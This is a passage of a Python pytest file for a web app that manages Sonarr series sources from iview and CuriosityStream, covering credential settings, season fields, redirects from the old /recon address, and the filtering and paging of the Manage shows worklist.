    assert credentials.get(store, "curiositystream") is None


def test_a_provider_nothing_asks_for_is_a_404(web_client):
    client, _, _ = web_client
    resp = client.post("/settings", data={"provider": "netflix",
                                          "username": "a", "password": "b"})
    assert resp.status_code == 404


def test_settings_says_when_the_environment_is_in_charge(web_client, monkeypatch):
    client, _, _ = web_client
    user_var, password_var = credentials.ENV_VARS["curiositystream"]
    monkeypatch.setenv(user_var, "operator@example.com")
    monkeypatch.setenv(password_var, "from-dot-env")

    body = client.get("/settings").get_data(as_text=True)

    assert user_var in body
    assert "operator@example.com" in body
    assert "from-dot-env" not in body


# ── a paid source is only offered once it can work ───────────────────────


def test_curiositystream_is_not_offered_without_a_login(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]

    body = client.get("/series/2").get_data(as_text=True)

    assert '<option value="iview"' in body
    assert '<option value="curiositystream"' not in body


def test_curiositystream_is_offered_once_a_login_is_set(web_client):
    client, _, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Missing Show", "monitored": True}]
    client.post("/settings", data={"provider": "curiositystream",
                                   "username": "viewer@example.com", "password": "hunter2"})

    body = client.get("/series/2").get_data(as_text=True)

    assert '<option value="curiositystream"' in body


def test_a_type_already_in_the_entry_is_always_offered(web_client):
    """Dropping it from the <select> would make the next save silently rewrite
    that source as whichever type happened to be first in the list."""
    client, config_path, _ = web_client
    config_path.write_text(
        "series:\n"
        "  - tvdb_id: 1\n"
        "    sources:\n"
        "      - type: curiositystream\n"
        "        series: '2'\n"
        "        season: 1\n",
        encoding="utf-8",
    )
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Curious Minds", "monitored": True}]

    body = client.get("/series/1/edit").get_data(as_text=True)

    assert '<option value="curiositystream" selected' in body
    assert 'name="s1_value" value="2"' in body
    assert 'name="s1_season" value="1"' in body


def test_a_curiositystream_source_saves_its_series_and_season(web_client):
    import ruamel.yaml
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Curious Minds", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1",
        "s1_type": "curiositystream",
        "s1_value": "https://curiositystream.com/series/2",
        "s1_season": "1",
        "confirm": "1",
    })

    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    source = next(s for s in doc["series"] if s["tvdb_id"] == 2)["sources"][0]
    assert source["series"] == "https://curiositystream.com/series/2"
    assert source["season"] == 1


def _saved_source(client, config_path, stype, value, season):
    import ruamel.yaml
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Curious Minds", "monitored": True}]
    client.post("/series/2", data={
        "source_count": "1", "s1_type": stype, "s1_value": value, "s1_season": season,
        "confirm": "1",
    })
    doc = ruamel.yaml.YAML().load(config_path.read_text(encoding="utf-8"))
    return dict(next(s for s in doc["series"] if s["tvdb_id"] == 2)["sources"][0])


def test_a_season_typed_against_a_type_that_takes_none_is_not_written(web_client):
    """Every source row has a Season field, whatever its type. iview swallows
    unknown options, so a season written into its entry would be a line of
    config.yml that silently does nothing."""
    client, config_path, _ = web_client

    assert _saved_source(client, config_path, "iview", "planet-america", "2") == {
        "type": "iview", "show": "planet-america"}


@pytest.mark.parametrize("stype, value, takes, written", [
    ("iview", "planet-america", True, {"type": "iview", "show": "planet-america", "season": 2}),
    ("curiositystream", "2", False, {"type": "curiositystream", "series": "2"}),
])
def test_which_types_take_a_season_is_the_source_class_saying_so(
        web_client, monkeypatch, stype, value, takes, written):
    """Source.takes_season, the same statement the scan's writers read, and not a
    type name the form keeps its own copy of. Flipped both ways, so a check on
    the name alone fails one of the two."""
    client, config_path, _ = web_client
    monkeypatch.setattr(REGISTRY[stype], "takes_season", takes)

    assert _saved_source(client, config_path, stype, value, "2") == written


def test_validation_is_given_the_credentials_file(web_client):
    client, config_path, _ = web_client
    _FakeSonarr.series = [{"tvdbId": 2, "title": "Curious Minds", "monitored": True}]

    client.post("/series/2", data={
        "source_count": "1", "s1_type": "iview", "s1_value": "a",
    })

    assert _FakeCheck.calls[0]["credentials_file"] == config_path.parent / "credentials.json"


# ── seasons_from: a floor, not a set ────────────────────────────────────────


def test_seasons_field_accepts_a_floor():
    """'2019+' is the honest way to say "the source doesn't reach back further".

    The list spelling of the same intent — [2019, 2020, ..., 2026] — stops
    including new seasons the moment the year ticks over, on a show numbered by
    calendar year, without saying so.
    """
    entry = web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x", "seasons": "2019+"})
    assert entry["seasons_from"] == 2019
    assert "seasons" not in entry


def test_a_floor_survives_a_round_trip_through_the_edit_form():
    entry = {"tvdb_id": 1, "seasons_from": 2019,
             "sources": [{"type": "iview", "show": "x"}]}
    form = web_module._form_from_entry(entry)
    assert form["seasons"] == "2019+"
    assert web_module._entry_from_form(1, {**form, "s1_type": "iview", "s1_value": "x"})[
        "seasons_from"] == 2019


def test_a_list_and_a_floor_together_is_refused():
    # each half alone is a good seasons field...
    for alone in ("2019+", "2021"):
        web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x", "seasons": alone})
    # ...and together they are refused
    with pytest.raises(ValueError):
        web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x",
                                        "seasons": "2019+, 2021"})


def test_a_floor_that_is_not_a_number_is_refused():
    with pytest.raises(ValueError):
        web_module._entry_from_form(1, {"s1_type": "iview", "s1_value": "x", "seasons": "recent+"})


# ── GET /manage ──────────────────────────────────────────────────────────────


def _manage_state(path, **kw):
    """A scan report on disk, in the shape manage.scan writes."""
    import json

    report = {
        "last_scan": dt.datetime.now(dt.timezone.utc).isoformat(timespec="seconds"),
        "first_ever": False,
        "counts": {"iview": 1599},
        "sonarr_series": 430,
        "configured": 16,
        "arrivals": [],
        "absent": [],
        "known": {},
        "added": [],
        "resolved": {},
    }
    report.update(kw)
    path.write_text(json.dumps(report), encoding="utf-8")
    return report


def _cutoff_cache(tmp_path, counts):
    """What the fetch loop last worked out about quality cutoffs, where the web
    container finds it.

    /manage never asks Sonarr this: the only way to ask is a library-wide query
    that took it 29 of the 31 seconds the page used to need, so the loop asks
    once a cycle and leaves the answer here (cutoffcache.py). An empty dict is
    a real answer — a cache exists and nothing is below its cutoff — and no
    file at all is the column nobody has asked for yet.
    """
    cutoffcache.write(tmp_path / "cutoff.json", counts)


def _drawn(client, url="/manage"):
    """The page's body, having first checked that it is the page.

    A good many of the assertions below are "X is not on the page", and the
    test client does not follow redirects — so a GET left pointing at a URL
    that has started answering 302 hands back werkzeug's redirect stub, and
    every absence is trivially true of it. Two of those tests are secret-leak
    guards. Used where a test asserts only absences.
    """
    resp = client.get(url)

    assert resp.status_code == 200, f"{url} answered {resp.status_code}"
    body = resp.get_data(as_text=True)
    assert _is_manage(body), f"{url} did not render Manage shows"
    return body


def _is_manage(body: str) -> bool:
    """Whether a body is the Manage shows page itself: the rail marks it as the
    current page, and it is the page's own content (its filter over a stored
    scan, or its empty state) rather than a refusal drawn at the same address,
    which leads with an error."""
    if 'href="/manage" aria-current="page"' not in body:
        return False
    return 'id="filter"' in body or ('<div class="empty">' in body and 'class="error"' not in body)


def _manage_empty(body: str) -> str | None:
    """Manage shows' empty state, the box drawn when no scan is stored, or None."""
    if not _is_manage(body) or 'id="filter"' in body:
        return None
    found = re.search(r'<div class="empty">(.*?)</div>', body, re.S)
    return found.group(1) if found else None


def _row(key, title, platform="iview", **kw):
    return {"platform": platform, "key": key, "title": title, "title_exact": False,
            "url": f"https://iview.abc.net.au/show/{key}", **kw}


def test_a_series_with_nothing_missing_says_so_rather_than_rendering_blank(web_client, tmp_path):
    """A run that found nothing to do produces no counts and no piles, so the
    status cell came out completely empty — which reads as a broken template
    rather than as the good news it is."""
    client, _, status_path = web_client
    _FakeSonarr.series = [{"tvdbId": 1, "title": "Already Configured", "id": 7, "monitored": True}]
    _FakeSonarr.progress_by_series_id = {7: {"present": 16, "missing": 0, "total": 16}}
    store = StatusStore(status_path)
    store.record(1, [])          # ran, wanted nothing, recorded nothing
    store.save()

    cell = _status_cell(client.get("/").get_data(as_text=True))

    # said, with the tick, rather than an empty cell
    assert re.search(r'<span class="soft"><svg class="i ok"[^>]*><use href="#i-check"></use></svg>[^<\s]', cell)
    # and it is not mistaken for a series that has never run
    assert "#i-help" not in cell


def test_manage_page_renders_with_no_scan_yet(web_client):
    client, _, _ = web_client
    resp = client.get("/manage")
    body = resp.get_data(as_text=True)
    assert resp.status_code == 200
    empty = _manage_empty(body)
    assert empty is not None
    # scanning is on, so the box says how often the loop scans, and doesn't send
    # the reader to Settings to turn it on
    assert re.search(r"\b7\b", empty)
    assert 'href="/settings"' not in empty


def test_a_state_file_that_is_not_there_reads_as_no_scan_and_not_as_a_crash(web_client,
                                                                            tmp_path):
    """The one operator-visible risk of renaming the state file: a deploy that
    rewrites config.yml and mistypes the `mv` leaves the page pointed at a path
    with nothing on it.

    That has to read as an empty page, not a broken one — the page is where
    somebody works out that the move didn't land. read_state catches everything
    and returns {}, so this holds; nothing pinned it against a *missing* file
    before, because every fixture writes one first.
    """
    client, _, _ = web_client
    absent = tmp_path / "not-moved-here.json"
    web_module.Config.load(None).manage.state_file = absent

    assert not absent.exists()
    assert web_module.manage_module.read_state(absent) == {}

    resp = client.get("/manage")

    assert resp.status_code == 200
    assert _manage_empty(resp.get_data(as_text=True)) is not None


# ── /recon, the address this page used to have ──────────────────────────────
#
# The test client does not follow a redirect, so a GET left pointing at the
# old path gets werkzeug's redirect stub back and every "X not in body"
# assertion on it is trivially true. Two of the tests that GET this page are
# secret-leak guards, so each of these asserts a 200 or something positive
# about the page rather than only an absence.


def test_the_old_address_keeps_the_search_and_the_sort_it_was_bookmarked_with(web_client):
    """A bookmark is the whole reason /recon still answers, and a bookmark of
    this page is rarely the bare URL: it is a search, a sort and an open
    region, which is the state the page puts in the query string precisely so
    it can be saved.

    Handed on as it arrived rather than rebuilt through url_for(**request.args)
    — that keeps the first of a repeated argument and drops the rest, and drops
    anything this build doesn't read.
    """
    client, _, _ = web_client
    saved = "?q=blue+sky&sort=series&dir=desc&page=3&open=tracked&x=1&x=2"

    resp = client.get(f"/recon{saved}")

    assert resp.status_code == 302
    assert resp.headers["Location"] == f"/manage{saved}"


def test_the_old_address_with_nothing_on_it_lands_on_the_bare_page(web_client):
    """No trailing "?": the canonical URL doesn't start accumulating an empty
    query string for everyone who followed an old link."""
    client, _, _ = web_client

    resp = client.get("/recon")

    assert resp.status_code == 302
    assert resp.headers["Location"] == "/manage"


def test_the_old_address_is_not_a_permanent_redirect(web_client):
    """302, not 301. A browser caches a permanent redirect for good, and the
    rollback for this rename puts /recon back and takes /manage away — which
    would leave the bookmark on a 404 that no reload clears."""
    client, _, _ = web_client

    assert client.get("/recon").status_code == 302


def test_nothing_can_build_a_link_to_the_old_address(web_client):
    """The redirect's endpoint is recon_moved, not recon, so url_for("recon")
    is a BuildError rather than a link that quietly sends every reader through
    a redirect. A 500 is the right answer for a template that tried."""
    from werkzeug.routing import BuildError

    client, _, _ = web_client

    with client.application.test_request_context():
        with pytest.raises(BuildError) as raised:
            web_module.url_for("recon")
        assert web_module.url_for("manage") == "/manage"

    assert "recon" in str(raised.value)


@pytest.mark.parametrize("old, new", [("/recon/add", "/manage/add"),
                                      ("/recon/source", "/manage/source")])
def test_a_button_pressed_in_a_tab_older_than_this_build_still_works(web_client, tmp_path,
                                                                     old, new):
    """The forms behind these are drawn fresh on every page load, so the only
    client that can reach the old paths is a tab opened before the rename —
    which, during a deploy, is likely to be the operator's own.

    307 rather than 308 for the same reason /recon is a 302, and rather than a
    405: it keeps the method and the body, is not cached, and cannot outlive a
    rollback.
    """
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])
    _in_sonarr(1)

    resp = client.post(old, data={"platform": "curiositystream", "key": "4242"})

    assert resp.status_code == 307
    assert resp.headers["Location"] == new


def test_the_body_survives_the_forward_to_the_new_post_path(web_client, tmp_path):
    """The half a 307 exists for: the form values have to arrive at the new
    handler, or the stale tab's click is lost with a redirect that looked
    fine."""
    client, config_path, _ = web_client
    _manage_state(tmp_path / "manage.json", candidates=[_alternate()])
    _in_sonarr(1)
    before = config_path.read_text(encoding="utf-8")

    resp = client.post("/recon/source", data={"platform": "curiositystream", "key": "4242"},
                       follow_redirects=True)

    assert resp.status_code == 200
    # the banner for the source written, linking to the series it went on
    assert 'href="/series/1/edit"' in _banner(resp.get_data(as_text=True))
    assert config_path.read_text(encoding="utf-8") != before, "and the write really happened"


def test_the_empty_manage_page_does_not_promise_a_scan_that_is_switched_off(web_client):
    """The empty state was drawn on "nothing stored" alone and never looked at
    manage.enabled, but the fetch loop gates the scan on it. With scanning off
    both halves of the sentence were wrong at once — nothing runs from the
    loop, and it is self-perpetuating, because with scanning off no scan is
    ever stored and this is the only thing that page can ever show."""
    client, _, _ = web_client
    cfg = web_module.Config.load(None)
    cfg.manage = ManageSpec(state_file=cfg.manage.state_file, enabled=False)

    off = _manage_empty(client.get("/manage").get_data(as_text=True))
    cfg.manage = ManageSpec(state_file=cfg.manage.state_file, enabled=True)
    on = _manage_empty(client.get("/manage").get_data(as_text=True))

    assert off is not None and on is not None
    assert off != on
    # off, it sends the reader to Settings to turn it on and says no interval
    # the loop isn't keeping...
    assert 'href="/settings"' in off and 'href="/settings"' not in on
    assert not re.search(r"\b7\b", off) and re.search(r"\b7\b", on)
    # ...and the CLI ignores the setting and still scans, so it is still offered
    assert "<code>" in off


def test_manage_lists_only_what_sonarr_could_take(web_client, tmp_path):
    """The page is a worklist, so a row nobody can act on has no business on it.

    A film can never enter Sonarr, and a show whose name matches two TVDB
    entries can't be resolved by any button here. Both used to be listed behind
    a <details>; between them they were two thirds of the page.
    """
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        absent=[
            _row("secret-river", "Secret River", real_title="The Secret River",
                 kind="series", tvdb_id=296404, tvdb_title="The Secret River",
                 year=2015, network="ABC TV", why=""),
            _row("firm", "Firm", real_title="The Firm", kind="feature",
                 why="a film, not a series — Sonarr holds television"),
            _row("poldark", "Poldark", real_title="Poldark", kind="series",
                 why="2 TVDB entries share that title (1975, 2015) — pick one by hand"),
        ],
    )

    body = client.get("/manage").get_data(as_text=True)

    assert "The Secret River" in body
    assert re.search(r'<span class="tvdb">[^<]*\b296404</span>', body)
    # exactly one Add form on the page, for the one row that can take it
    assert _add_forms(body) == 1
    # and no trace of the two that couldn't, not even as a refusal
    assert "The Firm" not in body
    assert "a film, not a series" not in body
    assert "Poldark" not in body
    assert "pick one by hand" not in body


def test_manage_headline_counts_the_addable_not_the_diff(web_client, tmp_path):
    """45% of iview's sitemap is films. A headline of "1566 not in Sonarr" reads
    as a backlog; 574 of them is the only number anybody can act on.

    The page no longer states the diff at all, not even as provenance. This is
    a Sonarr-only page, and "574 of 1566" invites the question the rest of it
    has stopped answering — what the other 992 are, which is films.
    """
    client, _, _ = web_client
    films = [_row(f"film-{i}", f"Film {i}", kind="feature", why="a film, not a series")
             for i in range(50)]
    good = _row("secret-river", "Secret River", real_title="The Secret River",
                kind="series", tvdb_id=296404, tvdb_title="The Secret River",
                year=2015, network="ABC TV", why="")
    _manage_state(tmp_path / "manage.json", absent=films + [good])

    body = client.get("/manage").get_data(as_text=True)

    assert _addable_count(body) == 1
    assert "Film 0" not in body
    # and the diff the films are hidden from is not stated: neither the 51 the
    # scan found nor the 50 left out is a number the page says. Read as text,
    # because a bare "51" also matched the last-scan timestamp whenever its
    # seconds were :51.
    said = set(re.findall(r"\d+", _reads(body.split("<h1>")[1].split("<script")[0])))
    assert not said & {"50", "51"}


def test_manage_hides_unaddable_arrivals_too(web_client, tmp_path):
    """Arrivals get the same filter. A newly arrived film is still a film."""
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        arrivals=[_row("new-film", "New Film", kind="feature", why="a film")],
        absent=[_row("new-film", "New Film", kind="feature", why="a film")],
    )

    body = _drawn(client)

    assert "New Film" not in body
    # nothing addable arrived, so nothing is marked new or offered
    assert 'class="pill pill-new"' not in body
    assert _add_forms(body) == 0


def _addable(key, title, platform="iview", **kw):
    return _row(key, title, platform=platform, real_title=title, kind="series",
                tvdb_id=abs(hash(key)) % 900000,
                tvdb_title=kw.pop("tvdb_title", title), year=2020, network="ABC TV",
                why="", **kw)


def _reads(cell: str) -> str:
    """A cell as what it says, tags gone.

    `.vh` spans go with them. Those are words drawn for a screen reader and
    nothing else — the "(new tab)" on every outbound link, the "different
    name: " before a TVDB name that disagrees — and folding them into a show's
    title would make every assertion about a name an assertion about the
    accessibility copy too. The tests that are about that copy read the markup.
    """
    return " ".join(re.sub(r"<[^>]+>", " ",
                           re.sub(r'<span class="vh">.*?</span>', "", cell, flags=re.S)).split())


def _shown(body: str) -> list[str]:
    """The name in the Show cell of every addable row on the page, in order.

    Counting a title in the body stopped meaning "one row" the moment TVDB's
    name became a column: the same show is usually in two cells on its own row.

    The pill marking a row as new is taken out, because it is in that cell and
    it is not part of the name — left in, every assertion about the order of
    these rows read "Bluey New" for the one row whose position was the point.
    Whether a row carries one is asserted on the cell itself, through _cell.
    """
    # the Show column is told by the label its cells carry in the add-from-sources
    # list (or in the fragment, which is nothing but that list), not by its words
    region = body.split('id="addable">', 1)[-1]
    label = re.search(r'<td class="title-cell" data-label="([^"]*)">', region)
    if not label:
        return []
    return [_reads(re.sub(r'<span class="pill[^>]*>.*?</span>', "", cell, flags=re.S))
            for cell in re.findall(rf'<td class="title-cell" data-label="{re.escape(label.group(1))}">(.*?)</td>',
                                   body, re.S)]


def _addable_count(body: str) -> int:
    """The number in the add-from-sources heading: the whole worklist."""
    heading = re.search(r'<h2 id="add">(.*?)</h2>', body, re.S).group(1)
    return int(re.findall(r"\d+", heading)[-1])


def _add_forms(body: str) -> int:
    """How many Add to Sonarr buttons the page offers: one form per addable row."""
    return body.count('action="/manage/add"')


def _banner(body: str) -> str:
    """The page's success banner, or "" when there is none."""
    found = re.search(r'<p class="banner">.*?</p>', body, re.S)
    return found.group(0) if found else ""


def _platformless(banner: str, platform: str) -> str:
    """A banner's words with the platform's name taken out, so two banners for
    two platforms can be compared for everything else they say."""
    return _said_as_text(banner).replace(web_module.catalogues.platform_name(platform), "P")


def _error(body: str) -> str:
    """The page's error line, as text, or "" when there is none."""
    import html
    found = re.search(r'<p class="error">.*?</p>', body, re.S)
    return html.unescape(" ".join(re.sub(r"<[^>]+>", " ", found.group(0)).split())) if found else ""


def _wired_log(body: str) -> dict | None:
    """The list of what the last scans wired up by themselves, or None when the
    page draws none: its summary, its body, and its rows' text."""
    found = re.search(r'<details class="quiet">\s*<summary>(.*?)</summary>(.*?)</details>', body, re.S)
    if not found:
        return None
    rows = re.findall(r'<div class="problem">(.*?)</div>', found.group(2), re.S)
    return {"summary": found.group(1), "body": found.group(2), "rows": " ".join(rows)}


def _source_forms(body: str) -> list[tuple[str, str]]:
    """(platform, key) of every Fetch / Also fetch button: the forms that post
    to /manage/source."""
    return re.findall(r'action="/manage/source">.*?name="platform" value="([^"]*)">\s*'
                      r'<input type="hidden" name="key" value="([^"]*)"', body, re.S)


def _cells(body: str, holding: str) -> list[str]:
    """Every cell of the first table row holding `holding`, in column order."""
    for row in re.findall(r"<tr>(.*?)</tr>", body, re.S):
        if holding in row:
            return [c.strip() for c in re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)]
    raise AssertionError(f"no row holding {holding!r}")


def _said_as_text(fragment: str) -> str:
    """A fragment as the words it says, entities read, whitespace folded."""
    import html
    return html.unescape(_reads(fragment))


# what each way Sonarr can fail sends the reader to check, as the config keys
# its sentence names, in order: the names are config.yml's and .env's, not copy
_NOT_RUNNING = ["sonarr.url", "config.yml", "SONARR_API_KEY", ".env"]
_THE_KEY = ["SONARR_API_KEY", ".env", "sonarr.url", "config.yml"]
_THE_ADDRESS = ["sonarr.url", "config.yml"]


def _codes(fragment: str) -> list[str]:
    return re.findall(r"<code>(.*?)</code>", fragment)


def _note_with(body: str, needle: str) -> str:
    """The `.note` paragraph holding `needle`, whitespace folded."""
    for note in re.findall(r'<p class="note">.*?</p>', body, re.S):
        if needle in note:
            return " ".join(note.split())
    raise AssertionError(f"no note holding {needle!r}")


def _tvdb_cell(body: str, name: str) -> str:
    """The TVDB cell holding `name`.

    The column shows TVDB's name on every row now, so "is it on the page" no
    longer distinguishes anything and an assertion about the emphasis has to
    be made against the one cell.
    """
    cells = [c for c in re.findall(r'<td class="tvdb-cell"[^>]*>.*?</td>', body, re.S)
             if name in c]
    assert len(cells) == 1, f"{name!r} is in {len(cells)} TVDB cells"
    return cells[0]


def test_the_tvdb_name_is_emphasised_only_when_it_is_really_a_different_name(web_client,
                                                                             tmp_path):
    """On the live catalogue 149 of 574 addable rows have a TVDB name that
    differs at all, and 123 differ only in case — iview title-cases every word
    where TVDB uses sentence case. Emphasising those buries the ones that
    mean something.

    What moved: TVDB's name used to be drawn *only* where it disagreed, so
    presence was the signal. It is a column now and is on every row, so the
    signal is full ink and a word for a screen reader instead — the four cases
    below are unchanged, and still exactly two of them mean anything. The
    folded-equal names being on the page is the point of the column, not a
    regression; what would be one is either of them carrying .renamed."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[
        # case only: iview's title-casing against TVDB's sentence case
        _addable("paddington", "The Adventures Of Paddington",
                 tvdb_title="The Adventures of Paddington"),
        # a curly apostrophe against a straight one is the same name
        _addable("anh", "Anh’s Brush with Fame", tvdb_title="Anh's Brush with Fame"),
        # a real difference: the qualifier disambiguates two shows
        _addable("cooked", "Cooked", tvdb_title="Cooked (2021)"),
        # and the one this exists to catch — punctuation is NOT folded, because
        # the dropped "!" is exactly how a wrong match gets in
        _addable("play-on", "Play On", tvdb_title="Play On!"),
    ])

    body = client.get("/manage").get_data(as_text=True)

    # the word for a screen reader is the hidden span leading the cell, ahead of
    # the link (every link also ends in a hidden span of its own: "new tab")
    said_aloud = re.compile(r'^<td class="tvdb-cell"[^>]*><span class="vh">')
    assert body.count('class="renamed"') == 2
    # the two that mean something carry both signals, so the row survives
    # being read in greyscale and being read aloud...
    for differs in ("Cooked (2021)", "Play On!"):
        assert 'class="renamed"' in _tvdb_cell(body, differs)
        assert said_aloud.match(_tvdb_cell(body, differs))
    # ...and the two that fold equal are in the column like every other row,
    # with nothing on them telling the reader to look twice
    for same in ("The Adventures of Paddington", "Anh&#39;s Brush with Fame"):
        assert "renamed" not in _tvdb_cell(body, same)
        assert not said_aloud.match(_tvdb_cell(body, same))


def test_manage_filters_the_addable_list_by_name(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[
        _addable("poldark", "Poldark"),
        _addable("bluey", "Bluey"),
        _addable("utopia", "Utopia"),
    ])

    body = client.get("/manage?q=blue").get_data(as_text=True)

    assert "Bluey" in body
    assert "Poldark" not in body
    assert "Utopia" not in body
    # the headline stays the size of the addable list; the match count is its
    # own line, so the provenance sum never counts filtered-out rows as films
    assert _addable_count(body) == 3
    matches = re.search(r'<p class="hint" id="matches"[^>]*>(.*?)</p>', body, re.S).group(1)
    assert re.findall(r"\d+", matches) == ["1"]


def test_manage_filter_also_searches_the_name_tvdb_gives_it(web_client, tmp_path):
    """The row shows the TVDB name when it differs, so it has to be searchable —
    otherwise the only visible text on a renamed row is the one thing the filter
    ignores."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[
        _addable("secret-river", "Secret River", tvdb_title="The Secret River"),
        _addable("bluey", "Bluey"),
    ])

    body = client.get("/manage?q=the+secret").get_data(as_text=True)

    assert "Secret River" in body
    assert "Bluey" not in body


def test_a_show_past_the_first_page_can_still_be_reached(web_client, tmp_path):
    """The page serves ADDABLE_PAGE_SIZE rows at a time, so a show on page 2 is
    not in this response at all and a browser-side filter would never see it.
    Nothing is held back any more — the pager reaches every row — but a search
    still has to run over the whole corpus, which is what makes it one press
    rather than five."""
    client, _, _ = web_client
    # named so they all sort ahead of the needle: the table is ordered by
    # Source then name before it is sliced, so what lands on page 2 is decided
    # by the name and not by the order the scan wrote them in
    rows = [_addable("show-%d" % i, "Another Show %d" % i)
            for i in range(web_module.ADDABLE_PAGE_SIZE + 40)]
    rows.append(_addable("needle", "Buried Treasure"))
    _manage_state(tmp_path / "manage.json", absent=rows)

    unfiltered = client.get("/manage").get_data(as_text=True)
    assert "Buried Treasure" not in unfiltered, "precondition: it is past page 1"

    filtered = client.get("/manage?q=buried").get_data(as_text=True)
    assert "Buried Treasure" in filtered
    assert _add_forms(filtered) == 1


def test_a_query_answers_with_one_list_and_nothing_beside_it(web_client, tmp_path):
    """Searching produces one result list. There was a second list above this
    one holding what had arrived since the last scan, and it had to step aside
    under a query or a search for one show returned it plus every unrelated
    arrival. The arrivals are in this list now, so there is nothing to step
    aside: a row that doesn't match isn't drawn, whether it is new or not."""
    client, _, _ = web_client
    _manage_state(
        tmp_path / "manage.json",
        arrivals=[_addable("brand-new", "Brand New Arrival")],
        absent=[_addable("brand-new", "Brand New Arrival"), _addable("poldark", "Poldark")],
    )

    filtered = client.get("/manage?q=poldark").get_data(as_text=True)

    assert "Brand New Arrival" not in filtered
    assert _add_forms(filtered) == 1


def test_an_arrival_is_listed_once_counted_once_and_marked(web_client, tmp_path):
    """Arrivals are a subset of absent, so while there were two sections they
    drew the same rows and one had to be subtracted from the other — which left
    the heading's count and the list under it disagreeing. One list: each row
    once, all of them counted, and the ones that arrived carry the pill."""
    client, _, _ = web_client
    new_row = _addable("brand-new", "Brand New Arrival")
    _manage_state(
        tmp_path / "manage.json",
        arrivals=[new_row],
        absent=[new_row, _addable("poldark", "Poldark")],
    )

    body = client.get("/manage").get_data(as_text=True)

    assert _shown(body) == ["Brand New Arrival", "Poldark"]
    assert _addable_count(body) == 2
    assert _add_forms(body) == 2
    # the markup, not the name: the rule that colours it is in the stylesheet
    # on every page
    assert body.count('class="pill pill-new"') == 1


def _facts(body: str) -> list[str]:
    """The value cells of /manage's summary table of scan facts, in order: the
    last scan, each platform's count, Sonarr's, and new since the last scan."""
    table = re.search(r'<table class="facts">(.*?)</table>', body, re.S).group(1)
    return [v.strip() for v in
            re.findall(r'<td class="title-cell">[^<]*</td>\s*<td>(.*?)</td>', table, re.S)]


def test_the_arrivals_metric_is_a_scan_fact_the_filter_does_not_move(web_client, tmp_path):
    """"New since last scan" sits in the table of scan facts, beside "iview: N
    shows" and "Sonarr: N series", neither of which the Filter box touches. It
    read off the display list, which is deliberately emptied while a query is
    live, so typing a show name rewrote a scan statistic to 0 — which reads as
    the scan having lost its arrivals, not as a filter side effect."""
    client, _, _ = web_client
    arrivals = [_addable("brand-new", "Brand New Arrival"), _addable("also-new", "Also New")]
    _manage_state(
        tmp_path / "manage.json",
        arrivals=arrivals,
        absent=arrivals + [_addable("poldark", "Poldark")],
    )

    plain = client.get("/manage").get_data(as_text=True)
    filtered = client.get("/manage?q=poldark").get_data(as_text=True)

    assert _facts(plain)[-1] == "2"
    # the filter moves none of the scan facts, which is the company it keeps
    assert _facts(filtered) == _facts(plain)
    assert "430" in _facts(plain)[-2]
    # ...and the rows it counts are in the one list, each with a pill, so
    # nothing on the page has to explain a difference between the two numbers
    assert plain.count('class="pill pill-new"') == 2


def test_manage_says_so_when_the_filter_matches_nothing(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[_addable("bluey", "Bluey")])

    body = client.get("/manage?q=zzzz").get_data(as_text=True)
    listed = body.split('<div id="addable">', 1)[1]

    # the empty state, naming what was searched for, in place of the list
    assert re.search(r'<div class="empty">\s*<strong>[^<]*zzzz', listed)
    assert _add_forms(body) == 0


def test_manage_says_when_a_scans_lookup_budget_ran_out(web_client, tmp_path):
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json",
                  absent=[_row("a", "A"), _row("b", "B")])

    body = client.get("/manage").get_data(as_text=True)

    # the two rows the scan never resolved, counted under the clock
    note = _note_with(body, "#i-clock")
    assert re.search(r"<span>\s*2\b", note)


def test_the_addable_rows_are_not_pushed_off_the_end_by_films(web_client, tmp_path):
    """The page size exists so a page isn't 1600 forms; it must not spend
    itself on the rows nobody can act on. Films are dropped before anything is
    sorted or sliced, so a page and a half of them doesn't fill page 1."""
    client, _, _ = web_client
    films = [_row(f"film-{i}", f"Film {i}", kind="feature", why="a film")
             for i in range(web_module.ADDABLE_PAGE_SIZE + 50)]
    real = _row("late", "Late Arrival", real_title="Late Arrival", kind="series",
                tvdb_id=1234, tvdb_title="Late Arrival", year=2026, why="")
    _manage_state(tmp_path / "manage.json", absent=films + [real])

    body = client.get("/manage").get_data(as_text=True)

    assert re.search(r'<span class="tvdb">[^<]*\b1234</span>', body)


def test_every_source_is_reachable_in_one_table(web_client, tmp_path):
    """One table for every platform, where it used to be one region each. A
    flat list said nothing about where a row came from at all — the only clue
    was the hostname of the link on the title — so the Source column carries
    that now, and the list is ordered by it, which is what the region summaries
    used to do for a reader who couldn't see the whole list at once."""
    client, _, _ = web_client
    _manage_state(tmp_path / "manage.json", absent=[
        _addable("bluey", "Bluey"),
        _addable("hard-quiz", "Hard Quiz"),
        _addable("3319", "Deep Time History", platform="curiositystream"),
    ])

    body = client.get("/manage").get_data(as_text=True)

    # the worklist is no longer a region at all, and the one region that is
    # left is a supporting section that isn't drawn here
    assert '<details class="region"' not in body
    assert _shown(body) == ["Bluey", "Hard Quiz", "Deep Time History"]
    assert _add_forms(body) == 3


def test_a_second_source_is_not_pushed_off_the_page_by_the_first(web_client, tmp_path):
    """The render cap used to apply to one flat list, and the scan walks
    platforms in order — so with 540 iview rows ahead of them, every
    CuriosityStream row fell off the end of the page and could only be found by
    searching for a show you had no way of knowing was there.

    Nothing is held back now, so the answer is structural: the table is sorted
